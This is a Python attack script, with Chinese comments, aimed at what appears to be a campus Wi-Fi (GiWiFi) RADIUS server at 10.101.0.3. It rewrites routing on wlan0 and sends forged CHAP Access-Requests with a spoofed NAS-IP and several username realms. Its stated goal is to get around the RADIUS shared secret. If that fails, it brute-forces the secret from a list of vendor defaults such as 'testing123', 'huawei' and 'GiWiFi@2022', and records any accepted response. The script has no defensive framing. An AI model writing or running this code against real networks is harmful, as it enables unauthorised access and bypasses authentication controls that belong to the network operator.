#!/usr/bin/env python3
"""RADIUS CHAP 认证：用 CHAP-Password 绕开 shared secret 依赖"""
import socket, subprocess, re, sys, time, os, struct, hashlib, json

BASE = "/root/workspace/v4"
OUT  = os.path.join(BASE, "radius5.txt")
LOG  = open(OUT, "a", encoding="utf-8")
def p(*a):
    s = " ".join(str(x) for x in a); print(s, flush=True); LOG.write(s+"\n"); LOG.flush()

P = "10.101.0.3"; GW = "172.25.0.1"
USER = "USER_ACCOUNT"; PWD = "USER_PASSWORD"

def ip_of():
    try:
        o = subprocess.run(["ip","addr","show","wlan0"], capture_output=True, text=True).stdout
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", o)
        return m.group(1) if m else None
    except Exception:
        return None

def set_route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via",GW,"dev","wlan0","table","500"],
              ["ip","route","replace","default","via",GW,"dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"], ["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c, capture_output=True)

def ready():
    if not ip_of(): return False
    s = socket.socket(); s.settimeout(4)
    try:
        s.connect((P, 80)); return True
    except Exception:
        return False
    finally:
        s.close()

def attr(t, val):
    if len(val) > 253: val = val[:253]
    return struct.pack(">BB", t, len(val)+2) + val

def chap_password(ident, pwd, challenge):
    """CHAP-Password = ident(1) + MD5(ident + password + challenge)"""
    h = hashlib.md5(bytes([ident]) + pwd.encode() + challenge).digest()
    return bytes([ident]) + h

def build_chap(username, pwd, sta_ip, ident_req=1, chap_id=1,
               chal_mode="reqauth", extra=None, nas_ip="10.101.0.3"):
    ra = os.urandom(16)
    if chal_mode == "reqauth":
        challenge = ra; extra_chal = b""
    elif chal_mode == "attr60":
        challenge = os.urandom(16); extra_chal = attr(60, challenge)
    else:
        challenge = ra; extra_chal = attr(60, ra)

    cp = chap_password(chap_id, pwd, challenge)
    a  = attr(1, username.encode())
    a += attr(3, cp)
    if extra_chal: a += extra_chal
    a += attr(4, socket.inet_aton(nas_ip))
    a += attr(8, socket.inet_aton(sta_ip))
    a += attr(44, b"1")
    if extra:
        for e in extra: a += e
    length = 20 + len(a)
    pkt = struct.pack(">BBH", 1, ident_req, length) + ra + a
    return pkt, ra, challenge

def send(pkt, timeout=5):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(pkt, (P, 1812)); d, _ = s.recvfrom(4096); return d
    except socket.timeout:
        return None
    except Exception as e:
        return ("ERR " + str(e)).encode()
    finally:
        s.close()

def parse(d):
    if not d or len(d) < 20 or d[:3] == b"ERR": return None
    code = d[0]; raw = d[20:]; attrs = []; i = 0
    while i + 2 <= len(raw):
        t = raw[i]; ln = raw[i+1]
        if ln < 2 or i + ln > len(raw): break
        attrs.append((t, raw[i+2:i+ln])); i += ln
    return {"code": code, "attrs": attrs}

def msg_of(r):
    if not r: return None
    for t, v in r["attrs"]:
        if t == 18: return v.decode("utf-8", "replace")
    return None

CODE = {2: "Access-Accept", 3: "Access-Reject", 11: "Access-Challenge"}

def show_attrs(r):
    NAMEMAP = {1:"User-Name",8:"Framed-IP",18:"Reply-Message",24:"State",
               25:"Class",26:"VSA",27:"Session-Timeout",28:"Idle-Timeout",
               44:"Acct-Session-Id",11:"Filter-Id"}
    for t, v in r["attrs"]:
        nm = NAMEMAP.get(t, "Attr-%d" % t)
        if t == 8 and len(v) == 4: val = socket.inet_ntoa(v)
        elif t == 18: val = v.decode("utf-8", "replace")
        elif t in (27, 28) and len(v) == 4: val = str(struct.unpack(">I", v)[0])
        else: val = v[:32].hex()
        p("      %-18s = %s" % (nm, val))

def main():
    p("\n" + "="*66)
    p("radius5 CHAP " + time.strftime("%H:%M:%S"))
    for _ in range(7200):
        if ready(): break
        time.sleep(2)
    else:
        p("等WiFi超时"); return
    set_route()
    IP = ip_of(); p("就绪 IP=" + str(IP))

    USERS = [USER, USER+"@giwifi", USER+"@sdjsxy", USER+"@default"]
    MODES = ["reqauth", "attr60", "both"]

    p("\n=== CHAP 认证测试 ===")
    p("  账号=" + USER + "  密码=" + PWD[:3] + "***")
    p("  属性: Attr-3 CHAP-Password + Attr-8 Framed-IP(" + str(IP) + ") + Attr-44 sessionId")
    p("")

    for uname in USERS:
        for mode in MODES:
            if not ready():
                p("网断，停"); return
            pkt, ra, chal = build_chap(uname, PWD, IP, ident_req=77,
                                       chap_id=1, chal_mode=mode)
            d = send(pkt); r = parse(d)
            if not r:
                p("  %-22s %-8s 无回包" % (uname, mode))
                continue
            cn = CODE.get(r["code"], "code=%d" % r["code"])
            m = msg_of(r)
            mark = ""
            if r["code"] == 2: mark = " 🔴🔴🔴 成功！"
            elif r["code"] == 11: mark = " ⚠️ Challenge"
            p("  %-22s %-8s %-16s %r%s" % (uname, mode, cn, m, mark))
            if r["code"] in (2, 11):
                show_attrs(r)
                p("       raw=" + d.hex())
                if r["code"] == 2:
                    json.dump({"accept": True, "user": uname, "mode": mode,
                               "hex": d.hex(), "ip": IP},
                              open(os.path.join(BASE, "CHAP_SUCCESS.json"), "w"), indent=1)
                    p("\n  ★ 已保存到 CHAP_SUCCESS.json")
                    return
            time.sleep(0.4)

    p("\n=== 失败 → 试 PAP 配合更多 secret ===")
    SECRETS = ["testing123","radius","secret","giwifi","sdjsxy","123456",
               "ne","netengine","huawei","h3c","portal","gportal","rad",
               "giwifi123","GiWiFi@2022","sdjsxy@2022","12345678","88888888"]
    for sec in SECRETS:
        if not ready(): p("网断，停"); return
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(4)
        try:
            ra = os.urandom(16)
            pb = PWD.encode()
            if len(pb) % 16: pb += b"\x00" * (16 - len(pb) % 16)
            h = hashlib.md5(sec.encode() + ra).digest()
            enc = bytes(x ^ y for x, y in zip(pb[:16], h))
            a = attr(1, USER.encode()) + attr(2, enc) + attr(4, socket.inet_aton(P))
            a += attr(8, socket.inet_aton(IP)) + attr(44, b"1")
            pkt = struct.pack(">BBH", 1, 90, 20 + len(a)) + ra + a
            s.sendto(pkt, (P, 1812))
            d, _ = s.recvfrom(4096)
            r = parse(d)
            if r:
                m = msg_of(r)
                cn = CODE.get(r["code"], "code=%d" % r["code"])
                mk = " 🔴" if r["code"] == 2 else ""
                p("  PAP secret=%-16s %-16s %r%s" % (sec, cn, m, mk))
                if r["code"] == 2:
                    p("  ★ secret 命中: " + sec)
                    return
        except socket.timeout:
            p("  PAP secret=%-16s 超时" % sec)
        except Exception as e:
            p("  PAP secret=%-16s ERR %s" % (sec, e))
        finally:
            s.close()
        time.sleep(0.4)

    p("\nDONE " + time.strftime("%H:%M:%S"))

if __name__ == "__main__":
    main()
